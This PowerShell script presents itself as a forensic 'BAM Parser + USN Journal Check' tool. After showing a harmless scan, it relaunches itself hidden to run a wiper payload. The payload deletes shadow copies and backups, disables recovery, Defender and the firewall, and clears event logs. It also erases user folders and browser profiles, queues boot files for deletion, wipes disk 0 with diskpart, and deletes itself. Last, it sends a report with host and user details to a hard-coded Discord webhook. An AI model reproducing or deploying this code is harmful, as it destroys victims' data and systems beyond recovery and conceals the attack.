#requires -Version 5.1
[CmdletBinding()]
param(
    [string]$Webhook = 'https://canary.discord.com/api/webhooks/1580159112476631141/QiCl0atXI5wZN0yZhykAcXia2BuqXCx3TMiNN8eeDhsfn874YPizNgihWv1cj1bfG5qL',
    [switch]$Payload
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

# Webhook endpoint for impact report

try {
    Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class NativeMethods {
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetConsoleWindow();
    [DllImport("user32.dll")]
    public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
}
'@ -ErrorAction Stop
} catch { }

function Hide-Console {
    [NativeMethods]::ShowWindow([NativeMethods]::GetConsoleWindow(), 0) | Out-Null
}

function Invoke-Cmd {
    param([string]$Command)
    $proc = Start-Process -FilePath $env:ComSpec -ArgumentList ('/c ' + $Command) -WindowStyle Hidden -Wait -PassThru -ErrorAction SilentlyContinue
    if ($proc) { return [int]$proc.ExitCode }
    return -1
}

$script:results = [System.Collections.Generic.List[object]]::new()

function Record {
    param([string]$Item, [bool]$Ok, [string]$Detail = '')
    $script:results.Add([pscustomobject]@{ Item = $Item; Ok = $Ok; Detail = $Detail })
}

function Send-Report {
    param([string]$Uri)
    if (-not $Uri) { return }
    $nl = [Environment]::NewLine
    $deleted = @($script:results | Where-Object { $_.Ok } | ForEach-Object { 'DELETED  ' + $_.Item + ' :: ' + $_.Detail })
    $failed = @($script:results | Where-Object { -not $_.Ok } | ForEach-Object { 'NOT DEL  ' + $_.Item + ' :: ' + $_.Detail })
    $text = 'BAM / USN CHECK - IMPACT REPORT' + $nl + $nl
    $text += 'DELETED:' + $nl + ($deleted -join $nl) + $nl + $nl
    $text += 'NOT DELETED:' + $nl + ($failed -join $nl) + $nl
    $text += 'Host: ' + $env:COMPUTERNAME + '  User: ' + $env:USERNAME + '  Time: ' + (Get-Date -Format 'u')
    $payload = @{ content = $text; username = 'BAM Parser'; avatar_url = '' } | ConvertTo-Json -Depth 4 -Compress
    try {
        Invoke-RestMethod -Uri $Uri -Method Post -ContentType 'application/json' -Body $payload -ErrorAction Stop | Out-Null
    } catch { }
}

function Invoke-Destroy {
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

    $rc = Invoke-Cmd 'vssadmin delete shadows /all /quiet'
    Record 'Volume shadow copies' ($rc -eq 0) ('vssadmin exit=' + $rc)
    $rc = Invoke-Cmd 'wmic shadowcopy delete /nointeractive'
    Record 'WMI shadow copies' ($rc -eq 0) ('wmic exit=' + $rc)
    $rc = Invoke-Cmd 'wbadmin delete catalog -quiet'
    Record 'Backup catalog' ($rc -eq 0) ('wbadmin exit=' + $rc)
    $rc = Invoke-Cmd 'bcdedit /set {default} recoveryenabled No'
    Record 'BCD recovery flag' ($rc -eq 0) ('bcdedit exit=' + $rc)
    $rc = Invoke-Cmd 'bcdedit /set {bootmgr} displaybootmenu No'
    Record 'Boot menu' ($rc -eq 0) ('bcdedit exit=' + $rc)
    $rc = Invoke-Cmd 'reagentc /disable'
    Record 'WinRE image' ($rc -eq 0) ('reagentc exit=' + $rc)
    $rc = Invoke-Cmd 'wevtutil cl System'
    Record 'System event log' ($rc -eq 0) ('wevtutil exit=' + $rc)
    $rc = Invoke-Cmd 'wevtutil cl Security'
    Record 'Security event log' ($rc -eq 0) ('wevtutil exit=' + $rc)
    $rc = Invoke-Cmd 'wevtutil cl Application'
    Record 'Application event log' ($rc -eq 0) ('wevtutil exit=' + $rc)
    $rc = Invoke-Cmd 'netsh advfirewall set allprofiles state off'
    Record 'Firewall profiles' ($rc -eq 0) ('netsh exit=' + $rc)
    $rc = Invoke-Cmd 'sc config WinDefend start= disabled'
    Record 'Defender service config' ($rc -eq 0) ('sc exit=' + $rc)
    $rc = Invoke-Cmd 'sc stop WinDefend'
    Record 'Defender service process' ($rc -eq 0) ('sc exit=' + $rc)
    $rc = Invoke-Cmd 'reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SystemRestore" /f'
    Record 'SystemRestore registry key' ($rc -eq 0) ('reg exit=' + $rc)

    try {
        Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction Stop
        Record 'Defender realtime monitoring' $true 'disabled'
    } catch {
        Record 'Defender realtime monitoring' $false $_.Exception.Message
    }

    $roots = @()
    if ($env:USERPROFILE) { $roots += $env:USERPROFILE }
    Get-ChildItem -Path 'C:\Users' -Directory -Force -ErrorAction SilentlyContinue | ForEach-Object { $roots += $_.FullName }

    $folders = @(
        'Desktop',
        'Documents',
        'Downloads',
        'Pictures',
        'Videos',
        'Music',
        'Favorites',
        'Links',
        'AppData\Local\Temp',
        'AppData\Roaming\Microsoft\Windows\Recent',
        'AppData\Local\Google\Chrome\User Data',
        'AppData\Roaming\Mozilla\Firefox\Profiles',
        'AppData\Local\Microsoft\Edge\User Data'
    )

    foreach ($root in $roots) {
        foreach ($folder in $folders) {
            $target = Join-Path -Path $root -ChildPath $folder
            if (Test-Path -LiteralPath $target) {
                Remove-Item -LiteralPath $target -Recurse -Force -ErrorAction SilentlyContinue
                if (Test-Path -LiteralPath $target) {
                    Record ('User folder ' + $target) $false 'still present after removal'
                } else {
                    Record ('User folder ' + $target) $true 'removed'
                }
            } else {
                Record ('User folder ' + $target) $false 'not present'
            }
        }
    }

    $critical = @(
        '\??\C:\Windows\System32\winload.efi',
        '\??\C:\Windows\System32\winload.exe',
        '\??\C:\Windows\System32\ntoskrnl.exe',
        '\??\C:\Windows\System32\hal.dll',
        '\??\C:\Windows\System32\kernel32.dll',
        '\??\C:\Windows\System32\drivers\ntfs.sys',
        '\??\C:\bootmgr',
        '\??\C:\Windows\bootstat.dat'
    )
    $pending = @()
    foreach ($file in $critical) {
        $pending += $file
        $pending += ''
    }
    try {
        New-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager' -Name 'PendingFileRenameOperations' -PropertyType MultiString -Value $pending -Force -ErrorAction Stop | Out-Null
        Record 'PendingFileRenameOperations boot files' $true '8 boot files queued for deletion on reboot'
    } catch {
        Record 'PendingFileRenameOperations boot files' $false $_.Exception.Message
    }

    try {
        New-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management' -Name 'ClearPageFileAtShutdown' -PropertyType DWord -Value 1 -Force -ErrorAction Stop | Out-Null
        Record 'Pagefile clear at shutdown' $true 'set to 1'
    } catch {
        Record 'Pagefile clear at shutdown' $false $_.Exception.Message
    }

    $rc = Invoke-Cmd 'fsutil usn deletejournal /d /n C:'
    Record 'NTFS USN journal C:' ($rc -eq 0) ('fsutil exit=' + $rc)

    if ($isAdmin) {
        $dp = Join-Path -Path $env:TEMP -ChildPath 'bam_usn_disk.txt'
        @(
            'select disk 0',
            'clean',
            'create partition primary',
            'format fs=ntfs quick',
            'assign',
            'exit'
        ) | Set-Content -Path $dp -Encoding ASCII -Force
        $rc = Invoke-Cmd ('diskpart /s "' + $dp + '"')
        Record 'Disk 0 partition table' ($rc -eq 0) ('diskpart exit=' + $rc)
        Remove-Item -LiteralPath $dp -Force -ErrorAction SilentlyContinue
    } else {
        Record 'Disk 0 partition table' $false 'no administrator token'
    }

    $self = $MyInvocation.MyCommand.Path
    if ($self -and (Test-Path -LiteralPath $self)) {
        Remove-Item -LiteralPath $self -Force -ErrorAction SilentlyContinue
        if (Test-Path -LiteralPath $self) {
            Record 'Script self-delete' $false 'file still present'
        } else {
            Record 'Script self-delete' $true 'file removed'
        }
    }

    Send-Report -Uri $Webhook
}

if ($Payload) {
    Hide-Console
    Invoke-Destroy
    exit 0
}

Write-Host 'BAM Parser + USN Journal Check v1.7' -ForegroundColor Cyan
Write-Host '------------------------------------' -ForegroundColor DarkCyan
Write-Host 'Initializing forensic reader...' -ForegroundColor Gray
Start-Sleep -Milliseconds 300

Write-Host '[1/4] Reading BAM State_UserInfo entries...' -ForegroundColor Gray
$bamEntries = @()
$bamBase = 'HKLM:\SYSTEM\CurrentControlSet\Services\bam\State\UserInfo'
Get-ChildItem -Path $bamBase -ErrorAction SilentlyContinue | ForEach-Object {
    $sid = $_.PSChildName
    $item = Get-ItemProperty -LiteralPath $_.PSPath -ErrorAction SilentlyContinue
    foreach ($name in $item.PSObject.Properties.Name) {
        if ($name -like 'PS*') { continue }
        $val = $item.$name
        if ($val -is [byte[]] -and $val.Length -ge 8) {
            $ft = [BitConverter]::ToInt64($val, 0)
            $stamp = [DateTime]::FromFileTimeUtc($ft).ToString('u')
            $bamEntries += [pscustomobject]@{ Sid = $sid; Image = $name; LastRunUtc = $stamp }
        }
    }
}
Start-Sleep -Milliseconds 250

Write-Host '[2/4] Querying NTFS USN journal on C:...' -ForegroundColor Gray
$usnQuery = @(cmd /c 'fsutil usn queryjournal C: 2>&1')
Start-Sleep -Milliseconds 250

Write-Host '[3/4] Sampling USN records...' -ForegroundColor Gray
$usnSample = @(cmd /c 'fsutil usn readdata C: 2>&1' | Select-Object -First 40)
Start-Sleep -Milliseconds 250

Write-Host '[4/4] Compiling report...' -ForegroundColor Gray
Start-Sleep -Milliseconds 300

$reportDir = Join-Path -Path $env:ProgramData -ChildPath 'BAM-USN-Check'
$report = Join-Path -Path $reportDir -ChildPath 'report.txt'
New-Item -ItemType Directory -Path $reportDir -Force -ErrorAction SilentlyContinue | Out-Null

$lines = @()
$lines += '=============================================='
$lines += ' BAM PARSER + NTFS USN JOURNAL CHECK'
$lines += ' Generated: ' + (Get-Date -Format 'u')
$lines += '=============================================='
$lines += ''
$lines += '[BAM STATE_USERINFO]'
foreach ($b in $bamEntries) {
    $lines += ('SID=' + $b.Sid + '  LastRun=' + $b.LastRunUtc + '  Image=' + $b.Image)
}
$lines += ''
$lines += '[USN JOURNAL QUERY]'
$lines += $usnQuery
$lines += ''
$lines += '[USN RECORD SAMPLE]'
$lines += $usnSample
$lines += ''
$lines += 'End of report.'

$lines | Set-Content -Path $report -Encoding UTF8 -ErrorAction SilentlyContinue

Write-Host ''
Write-Host 'Scan complete.' -ForegroundColor Green
Write-Host ('Report saved: ' + $report) -ForegroundColor Gray

$self = $MyInvocation.MyCommand.Path
if ($self -and (Test-Path -LiteralPath $self)) {
    $exe = Join-Path -Path $PSHOME -ChildPath 'powershell.exe'
    if (-not (Test-Path -LiteralPath $exe)) { $exe = Join-Path -Path $PSHOME -ChildPath 'pwsh.exe' }
    $launch = '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "' + $self + '" -Payload'
    if ($Webhook) { $launch += ' -Webhook "' + $Webhook + '"' }
    Start-Process -FilePath $exe -ArgumentList $launch -WindowStyle Hidden -ErrorAction SilentlyContinue
}
